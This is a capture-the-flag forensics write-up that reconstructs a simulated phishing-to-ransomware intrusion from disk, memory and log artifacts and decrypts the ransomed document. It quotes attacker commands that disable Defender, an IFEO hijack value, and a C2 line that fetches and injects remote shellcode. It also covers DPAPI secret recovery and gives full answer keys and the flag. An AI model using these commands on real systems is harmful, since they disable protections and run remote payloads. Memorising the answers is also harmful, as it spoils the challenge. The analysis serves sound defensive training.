# The Apex Affair

**Category:** Forensics · **Points:** 500 · **Solves at capture:** 0 · **Flag:** `COMPFEST18{th1s_chall3nges_was_cool_right?_eARoUrOgjNFnCNSG}`

---

## Challenge Description

> Northbridge Industrial Solutions is preparing a confidential acquisition when Finance Manager Edward reports files became inaccessible. A phishing message may have started it. Analyze the forensic artifacts (an AD1 disk image, memory dump, EVTX/Sysmon logs, Outlook cache), trace the intrusion, and uncover what happened before the files were encrypted.

Five-part questionnaire covering initial access, malware behaviour, C2 communications, memory forensics, and finally decrypting the ransomed document. All times are UTC.

---

## Initial Analysis

### Artifact Set

The challenge ships two heavy artifacts (not stored in this repo — sandbox-only):

| Artifact | What it is |
|---|---|
| `disk.ad1` | FTK-format logical forensic image of Edward's Windows workstation |
| `day2.dump` | VirtualBox ELF core dump — a snapshot of RAM |

Supporting evidence embedded in the disk image includes Sysmon + PowerShell + Security + Defender EVTX logs, Outlook OST cache, a Zoom encrypted database, prefetch files, and the final ransomed document.

### Why Custom AD1 Parsing Was Needed

AccessData's AD1 format is not natively understood by most open-source tooling. The standard `dissect.evidence` Python library can read it, but navigating the tree by hand is slow for an image of this size. We wrote four thin wrappers around it.

**`list_ad1.py`** — dumps every path and size to a TSV in one pass:

```python
from dissect.evidence.ad1.ad1 import AD1
from pathlib import Path
fs = AD1([Path('disk.ad1')]); e = fs.root
```

**`ad1_nav.py`** — interactive breadcrumb navigator. Pass path components as arguments and it lists the children of that node:

```
python ad1_nav.py Users edwar OneDrive Documents
```

**`ad1_extract.py`** — recursively pulls an entire subtree or a glob-filtered selection out to a local directory:

```
# Extract the whole Chrome directory
python ad1_extract.py tree "Program Files/Google/Chrome" ./extracted/chrome

# Extract only EVTX files from the Logs folder
python ad1_extract.py select "Windows/System32/winevt/Logs" "*.evtx" ./extracted/evtx
```

**`ad1_find.py`** — grep-style filename search across the entire image.

### Memory Triage — Turning the ELF Core Into Raw RAM

VirtualBox saves memory as an ELF core file. Volatility does not speak that format directly. Two steps were required.

**Step 1 — flatten ELF to raw (`elf_to_raw.py`):**

The script reads the ELF program headers, finds every `PT_LOAD` segment, and copies each segment's file bytes to the correct physical address in a zero-padded output file. The output (`day2.raw`) is a flat RAM image Volatility can map:

```
python elf_to_raw.py day2.dump day2.raw
```

**Step 2 — custom Volatility stacker (`vol_plugins/vboxstacker.py`):**

Even as a raw file, the image needs the correct page-table base (DTB) to walk Windows virtual memory. We hard-coded `0x1ae000` — the DTB confirmed correct by `vol3 -f day2.raw windows.info` after the stacker was loaded. The plugin registers itself as a stacker so Volatility auto-applies the Intel layer without needing extra flags:

```python
context.config[...]['page_map_offset'] = 0x1ae000
return intel.WindowsIntel32e(context, config_path=cp, name=new_name, metadata={'os': 'Windows'})
```

Usage:

```bash
vol3 --plugin-dirs vol_plugins/ -f day2.raw windows.pslist
```

### EVTX Triage

Extracted all EVTX files from the image and ran `python-evtx` across them. The highest-signal sources turned out to be:

- **Sysmon (Event ID 1 / 10 / 13)** — process creation, registry modifications
- **Microsoft-Windows-PowerShell/Operational** — script block logging
- **Microsoft-Windows-Windows Defender/Operational** — exclusion additions
- **Security (4688)** — process audit trail

---

## The Investigation / Core Findings

### Stage 1 — Initial Access: Phishing via Outlook

The first suspicious message landed in Edward's Outlook mailbox at **2026-08-15 08:45:38 UTC**. The follow-up lure carried the subject:

```
Update Your Browser - Download the Latest Google Chrome
```

Classic urgency-driven phishing. No credential harvesting — the goal was direct code execution via a convincing software-update pretext. Edward ran the attached MSI at **2026-08-15 16:42:36 UTC**, roughly eight hours after the first email.

### Stage 2 — Execution: What the MSI Actually Did

An MSI is a Windows Installer database. Beyond copying files it can embed arbitrary binaries and execute them via **Custom Actions** — a standard but frequently abused feature. The malicious MSI contained an embedded binary called `GoogleChromeUpdater` (camouflage name). Its custom action dropped a DLL and executed it:

```
rundll32.exe "C:\Users\Public\chrome_update.dll",Drop
```

The DLL then wrote two more executables into the Chrome directory to blend with legitimate Chrome files:

```
C:\Program Files\Google\Chrome\GoogleUpdater.exe
C:\Program Files\Google\Chrome\software_reporter_tool.exe
```

### Stage 3 — Defence Evasion

The dropper immediately began neutering Microsoft Defender via four sequential `GoogleUpdater.exe` invocations (recovered from Sysmon Event ID 1 records):

```
GoogleUpdater.exe "add-exclusion" "Paths" "C:\Program Files\Google\Chrome"
GoogleUpdater.exe "secengine" "disable"
GoogleUpdater.exe "tp" "off"
GoogleUpdater.exe "rtp" "off"
```

The exclusion was applied at **2026-08-15 16:48:38 UTC** — confirmed by a Defender operational log entry. This ensured the subsequent payload files would not be scanned.

The malware also redirected the Windows Security tray icon using **Image File Execution Options (IFEO)** — a registry mechanism that can silently replace one executable with another at launch time:

```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\
    SecurityHealthSystray.exe\Debugger = systray.exe
```

With `SecurityHealthSystray.exe` hijacked, the system tray would show no security warnings even while Defender was partially disabled.

### Stage 4 — Persistence

The RAT established persistence at **2026-08-15 16:49:32 UTC** via a Registry Run key, mapping to MITRE ATT&CK **T1547.001** (Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder). This ensured the RAT would survive reboots and re-establish its C2 connection automatically.

### Stage 5 — Command and Control via Google Calendar

The RAT did not connect to a dedicated C2 server. Instead it abused **Google Calendar** as a covert communication channel — Google traffic is common and rarely blocked or flagged.

The calendar ID recovered from the RAT's configuration (extracted from process memory):

```
18a7bdbf39f6baa148901225fa21b72cfe492720379a04f2068e1d364db65457@group.calendar.google.com
```

The RAT used two event fields as a simple command/response protocol:

- **Summary** — victim identifier
- **Description** — command text (attacker → victim) or output (victim → attacker)

We recovered the credentials (service-account JSON and calendar ID) from the extracted RAT binary and replayed the calendar query with `query_calendar.py`:

```python
creds = service_account.Credentials.from_service_account_info(info,
    scopes=['https://www.googleapis.com/auth/calendar.readonly'])
s = build('calendar', 'v3', credentials=creds, cache_discovery=False)
res = s.events().list(calendarId=cal,
    timeMin='2026-08-14T00:00:00Z', timeMax='2026-08-18T00:00:00Z',
    singleEvents=True, orderBy='startTime',
    maxResults=2500, showDeleted=True).execute()
```

The `showDeleted=True` parameter was essential — the attacker had deleted events after reading responses, but Google Calendar preserves them in a cancelled state.

The first C2 command issued was `systeminfo` — a standard Windows recon command giving OS version, hotfixes, hostname, memory, and domain info. The first session ran until **2026-08-15 17:11:14 UTC**.

The next day the attacker enumerated running processes with a batch loop:

```bat
for /f "tokens=1" %%i in ('tasklist /nh') do @echo %%i
```

### Stage 6 — Credential Recovery and Zoom Data Theft

The disk image contained an encrypted Zoom database (`zoomus.enc.db`). The decryption key was stored as a DPAPI-protected blob named `win_osencrypt_key`.

**DPAPI** (Windows Data Protection API) encrypts secrets using keys derived from the user's login credentials — normally safe, but recoverable from memory if the master key is present. Using `pypykatz` with our Volatility memory image, we extracted the DPAPI master key for GUID `8f19e6c9-b1b7-471e-9df2-a6e7bfce331f`.

Decrypting the blob produced the SQLCipher passphrase:

```
KEqrg7kVO1xP2BqJG9fZUpMyWblZFQWuClvZb0EYIzw=
```

The database opened with `sqlcipher` using these settings:

```sql
PRAGMA cipher_page_size = 1024;
PRAGMA kdf_iter = 4000;
PRAGMA cipher_hmac_algorithm = HMAC_SHA512;
PRAGMA cipher_kdf_algorithm = PBKDF2_HMAC_SHA512;
```

Inside, the profile blob had a second layer: AES-GCM, with the key as `SHA256(passphrase_as_ascii)`. After parsing the serialised format `[1-byte IV len][IV][2-byte AAD len][AAD][4-byte LE ciphertext len][ciphertext][16-byte tag]` and decrypting, the victim's display name was `Edward Collins10`.

### Stage 7 — Shellcode Injection and Ransomware Delivery

The final Calendar command recovered from Notepad's process memory:

```
inject http://192.168.56.1/patch.bin|
```

The Calendar response confirmed success:

```
Success: Injected to notepad.exe
```

The injection start address was `0x00000151C1E20000`.

**Recovering `patch.bin` from RAM:**

The HTTP response body was still present in physical memory as Ethernet/TCP fragments — never written to disk. We carved every Ethernet frame matching the stream from `192.168.56.1:80`, ordered TCP segments by sequence number, deduplicated retransmissions, and reassembled the HTTP body. The result was exactly 241,260 bytes:

```
SHA-256: 9e2413e4d0469a25c7840872f5fa98d93c4bb1c2f9a0d184f47eadaf808fefcf
```

**Unpacking Donut:**

The shellcode was produced by [Donut](https://github.com/TheWover/donut), a tool that wraps PE executables into position-independent shellcode so they can be injected into arbitrary processes. We extracted the embedded PE using `extract_dotnet_bundle.py`.

The ransomware PE was a .NET single-file bundle — a format introduced in .NET 5 where the runtime and all assemblies are packed into one self-contained executable. The bundle header is located via a fixed signature:

```python
sig = bytes.fromhex("8b1202b96a612038727b930214d7a03213f5b9e6efae3318ee3b2dce24b36aae")
i = p.find(sig)
```

Each embedded file entry records its offset, compressed size, and a LEB128-encoded name. The script decompresses (raw DEFLATE) and writes each component. Static analysis of the extracted assemblies revealed strings pointing to:
- `SHA256`, `ChainingModeCBC` — encryption primitives
- `ethereum-sepolia-rpc.publicnode.com` — the C2 oracle
- `Apex_Orion_Acquisition_Proposal.docx` — the target file
- `{VICTIM_ID}` — placeholder for a per-victim lookup

### Stage 8 — Blockchain Key Distribution

Rather than embedding key material per-victim in the binary, the ransomware queries an **Ethereum smart contract** on the Sepolia test network to fetch victim-specific encryption parameters. This makes the keys impossible to recover without blockchain access — unless you can reverse the query yourself.

Contract address: `0x08FE9fc8288Cf5D5EE5f4F69c0e4f774FFA275d4`

The function selector `0x8fe24bdb` was visible as a constant in the contract-query routine. The victim identifier (derived from the machine's hardware fingerprint) was:

```
B4A7E966170BC4C201370A71777FA125903F5E2A76892C123E0FE6B557158AC2
```

We replicated the `eth_call` directly:

```bash
curl https://ethereum-sepolia-rpc.publicnode.com \
  -H 'content-type: application/json' \
  --data '{
    "jsonrpc":"2.0","method":"eth_call",
    "params":[{
      "to":"0x08FE9fc8288Cf5D5EE5f4F69c0e4f774FFA275d4",
      "data":"0x8fe24bdbB4A7E966170BC4C201370A71777FA125903F5E2A76892C123E0FE6B557158AC2"
    },"latest"],"id":1}'
```

The ABI-decoded response contained everything needed to recover the file:

```
Encrypted seed:  a545e0a8c675ce955431882c239e555e2de01b6bf63cd0c84514627cc306481f
Salt:            7a89a98c355a84e98a3f4ef3045871d4
KDF rounds:      4096
Ransom extension: .jay
```

It also included the ransom note template demanding 10 ETH to wallet `0xcd02c89DeF2A9Aa64598CbA248c37D833AFE92D8`.

### Stage 9 — Decrypting the Ransomed Document

The encrypted file:

```
C:\Users\edwar\OneDrive\Documents\Workspace\Finance\Executive\Apex_Orion_Acquisition_Proposal.docx.jay
```

The ransomware used AES-128-CBC. The key derivation was reconstructed by reverse engineering the .NET assemblies:

**Step 1 — Decrypt the contract seed.**
The ransomware XORs the contract's encrypted seed with `SHA256(victim_id || salt)`:

```python
mask = sha256(victim_id + salt).digest()
seed = bytes(a ^ b for a, b in zip(encrypted_seed, mask))
```

**Step 2 — Recover the Machine GUID.**
The KDF also consumes the Windows `MachineGuid` registry value. We recovered it from the SOFTWARE hive still resident in memory: `fd2bcf5a-dee6-408e-bf19-c38028a5f1a6`.

**Step 3 — Derive the AES key.**
Starting from `HMAC-SHA256(seed, machine_guid || salt)`, the malware iterates 4,095 more HMAC rounds:

```python
state = hmac.new(seed, machine_guid + salt, sha256).digest()
for _ in range(1, 4096):
    state = hmac.new(seed, state, sha256).digest()
key = state[:16]   # first 16 bytes = AES-128 key
```

**Step 4 — Derive the IV.**
The IV is file-path-specific, preventing a single key from decrypting every victim's files:

```python
iv = hmac.new(seed, original_full_path, sha256).digest()[:16]
```

**Step 5 — Decrypt and verify.**

```python
from Crypto.Cipher import AES

ciphertext = open("Apex_Orion_Acquisition_Proposal.docx.jay", "rb").read()
plaintext  = AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext)
padding    = plaintext[-1]
plaintext  = plaintext[:-padding]   # strip PKCS#7 padding
open("Apex_Orion_Acquisition_Proposal.docx", "wb").write(plaintext)
```

The output started with `PK` — the ZIP magic bytes used by modern Office documents. `unzip -t` confirmed every component intact.

Recovered document SHA-256: `d33cc7764e98bcdef507065dc96d4b2e5fd2af0ec95d60e9b4e115fa75b2ea5e`

---

## Tooling & Exploitation

All helper scripts are included next to this README. None of them require the raw artifacts to read — they are reference implementations of the techniques described above.

| Script | Purpose |
|---|---|
| `list_ad1.py` | One-shot TSV dump of every path in `disk.ad1` |
| `ad1_nav.py` | Interactive AD1 tree navigator; pass path components as arguments |
| `ad1_find.py` | Filename search across the AD1 image |
| `ad1_tree.py` | Recursive listing of an AD1 subtree |
| `ad1_extract.py` | Extract a subtree (`tree`) or filtered files (`select`) from the AD1 image |
| `elf_to_raw.py` | Convert a VirtualBox ELF core dump to a flat raw memory image |
| `vol_plugins/vboxstacker.py` | Volatility 3 automagic stacker that maps the raw image through an Intel32e page table at DTB `0x1ae000` |
| `extract_dotnet_bundle.py` | Parse and decompress a .NET single-file bundle; recovers every embedded assembly |
| `query_calendar.py` | Re-query the attacker's Google Calendar using service-account credentials extracted from the RAT |

> **Safety note:** The malware artifacts (MSI, DLL, shellcode, ransomware PE) are not distributed here. Any analysis should be performed inside an isolated sandbox with no outbound network access.

---

## Key Artifacts & Answers

### Part 1 — Initial Access

| Question | Answer |
|---|---|
| Phishing application | `Outlook` |
| First phishing email timestamp | `2026-08-15 08:45:38` |
| Follow-up email subject | `Update Your Browser - Download the Latest Google Chrome` |
| MSI execution timestamp | `2026-08-15 16:42:36` |

### Part 2 — Malware Behaviour

| Question | Answer |
|---|---|
| Embedded binary name | `GoogleChromeUpdater` |
| DLL execution command | `rundll32.exe "C:\Users\Public\chrome_update.dll",Drop` |
| Additional executables dropped | `C:\Program Files\Google\Chrome\GoogleUpdater.exe` · `C:\Program Files\Google\Chrome\software_reporter_tool.exe` |
| Defender exclusion timestamp | `2026-08-15 16:48:38` |
| IFEO registry value | `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\SecurityHealthSystray.exe\Debugger=systray.exe` |
| Persistence MITRE technique | `T1547.001` |
| Persistence timestamp | `2026-08-15 16:49:32` |

### Part 3 — C2 and Credential Theft

| Question | Answer |
|---|---|
| C2 service abused | `Google Calendar` |
| Calendar ID | `18a7bdbf39f6baa148901225fa21b72cfe492720379a04f2068e1d364db65457@group.calendar.google.com` |
| Event fields used | `Summary` (victim ID) · `Description` (command / output) |
| First attacker command | `systeminfo` |
| Last first-session command time | `2026-08-15 17:11:14` |
| Process enumeration command | `for /f "tokens=1" %%i in ('tasklist /nh') do @echo %%i` |
| Zoom decryption key (Base64) | `KEqrg7kVO1xP2BqJG9fZUpMyWblZFQWuClvZb0EYIzw=` |
| Zoom display name | `Edward Collins10` |

### Part 4 — Injection and Shellcode

| Question | Answer |
|---|---|
| Injected process and start address | `Notepad.exe;0x00000151C1E20000` |
| `patch.bin` SHA-256 | `9e2413e4d0469a25c7840872f5fa98d93c4bb1c2f9a0d184f47eadaf808fefcf` |

### Part 5 — Ransomware and Decryption

| Question | Answer |
|---|---|
| Smart contract address | `0x08FE9fc8288Cf5D5EE5f4F69c0e4f774FFA275d4` |
| Function selector | `0x8fe24bdb` |
| Contract config (seed; salt; rounds) | `a545e0a8c675ce955431882c239e555e2de01b6bf63cd0c84514627cc306481f;7a89a98c355a84e98a3f4ef3045871d4;4096` |
| Recovered document SHA-256 | `d33cc7764e98bcdef507065dc96d4b2e5fd2af0ec95d60e9b4e115fa75b2ea5e` |

---

## Full Attack Timeline

| Time (UTC) | Event |
|---|---|
| 2026-08-15 08:45:38 | First phishing email arrived in Outlook |
| 2026-08-15 16:42:36 | Edward executed the malicious MSI |
| 2026-08-15 16:48:38 | Defender exclusion added for Chrome directory |
| 2026-08-15 16:49:32 | RAT persistence established (T1547.001) |
| 2026-08-15 17:11:14 | Final C2 command before first session ended |
| 2026-08-16 (morning) | RAT resumed; process enumeration; `patch.bin` injected into Notepad |
| 2026-08-16 05:20:16 | Acquisition proposal encrypted as `.jay` file |

---

## Flag

```
COMPFEST18{th1s_chall3nges_was_cool_right?_eARoUrOgjNFnCNSG}
```

---

## Key Takeaways

**No single source tells the whole story.** This challenge deliberately spread evidence across six artifact types: Outlook cache, EVTX/Sysmon logs, process memory, physical network frames, the blockchain, and the encrypted file. Disk showed what survived; memory showed what happened in between; the blockchain provided the last piece the attacker thought was safely off-machine.

**Google Calendar C2 is a real technique.** Legitimate SaaS traffic blends perfectly with normal enterprise network flows. Detection requires inspecting the *content* of requests to trusted domains, not just the destination.

**Donut + .NET single-file bundles are a common evasion combo.** The shellcode wrapping and bundle format both aim to frustrate static analysis. Knowing the .NET bundle signature and the LEB128-encoded manifest format lets you recover embedded assemblies without running the payload.

**Blockchain key distribution is novel and effective.** The attacker's keys are immutable, publicly readable, but completely out of reach unless you can identify the victim ID. Reversing the KDF — including the machine-specific `MachineGuid` input — was the crux of the final decryption step.

**DPAPI is only as strong as the memory boundary.** Application secrets protected by DPAPI (Zoom, browsers, credential managers) can be recovered from a live memory dump if the right master key is present. Always treat memory images as containing all in-memory secrets.

**Tools worth remembering:**
- `dissect.evidence` — Python library for AD1/E01 forensic image parsing without commercial tools
- `volatility3` with custom stackers — flexible enough to handle non-standard memory formats
- `pypykatz` — DPAPI master key recovery from Windows memory dumps
- `sqlcipher` — encrypted SQLite used by many Windows and mobile applications
- Donut's bundle signature (`8b1202b9...`) — useful to grep for when unpacking shellcode
